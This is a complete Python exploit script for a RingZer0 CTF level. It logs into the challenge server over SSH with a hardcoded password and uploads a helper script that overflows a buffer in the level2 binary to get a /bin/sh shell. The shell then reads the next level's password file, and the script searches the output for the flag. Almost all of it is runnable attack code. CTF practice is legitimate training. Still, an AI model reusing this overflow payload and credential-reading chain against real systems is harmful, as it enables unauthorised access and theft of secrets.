#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10080
LEVEL2_PASSWORD = os.environ.get("LEVEL2_PASSWORD", "TJyK9lJwZrgqc8nIIF6o")
NONCE = os.environ.get("VERIFY_NONCE", "manual")

REMOTE = r'''#!/usr/bin/python2
import os
import pty
import re
import select
import subprocess
import sys
import time

nonce = os.environ.get("VERIFY_NONCE", "manual")

# command[64] starts 96 bytes below user[32].  Put the executable path at the
# start of command, terminate it for execve(), then pad through pass into user.
prefix = "/bin/sh\x00"
payload = prefix + ("A" * (96 - len(prefix))) + "root\x00"
master, slave = pty.openpty()
p = subprocess.Popen(["/levels/level2"], stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)
chunks = []

def read_some(deadline):
    while time.time() < deadline:
        r, _, _ = select.select([master], [], [], 0.05)
        if not r:
            continue
        try:
            data = os.read(master, 4096)
        except OSError:
            break
        if not data:
            break
        chunks.append(data)

os.write(master, "nobody\n")
read_some(time.time() + 0.2)
os.write(master, "Ksdkjkk32avsh\n")
read_some(time.time() + 0.2)
os.write(master, payload + "\n")
read_some(time.time() + 0.4)
os.write(master, "printf 'REMOTE_NONCE:%s\\n'\ncat /home/level3/.pass\nexit\n" % nonce)
read_some(time.time() + 2.0)
try:
    p.terminate()
except Exception:
    pass
try:
    os.close(master)
except Exception:
    pass
out = "".join(chunks)
err = ""
sys.stdout.write("LOCAL_NONCE:%s\n" % nonce)
sys.stdout.write(out)
sys.stderr.write(err)
m = re.search(r"FLAG-[A-Za-z0-9_{}()@!#$%^&*+=:;,.?/|~`'\"<>\\\[\]-]+", out + "\n" + err)
if m:
    sys.stdout.write("FLAG:%s\n" % m.group(0))
    sys.exit(0)
m = re.search(r"(?m)^([A-Za-z0-9]{16,64})\s*$", out + "\n" + err)
if m:
    sys.stdout.write("PASSWORD:%s\n" % m.group(1))
    sys.exit(0)
sys.exit(1)
'''


def main():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(
        HOST,
        port=PORT,
        username="level2",
        password=LEVEL2_PASSWORD,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    path = "/tmp/codex_l2_runner_%d.py" % int(time.time())
    cmd = "cat > %s <<'PY'\n%s\nPY\nVERIFY_NONCE=%s /usr/bin/python2 %s; rc=$?; rm -f %s; exit $rc" % (
        path,
        REMOTE,
        NONCE,
        path,
        path,
    )
    stdin, stdout, stderr = c.exec_command(cmd, timeout=30)
    out = stdout.read().decode("latin-1", "replace")
    err = stderr.read().decode("latin-1", "replace")
    rc = stdout.channel.recv_exit_status()
    print(out, end="" if out.endswith("\n") else "\n")
    if err:
        print("STDERR:")
        print(err, end="" if err.endswith("\n") else "\n")
    print("RC:%d" % rc)
    c.close()
    return rc


if __name__ == "__main__":
    sys.exit(main())
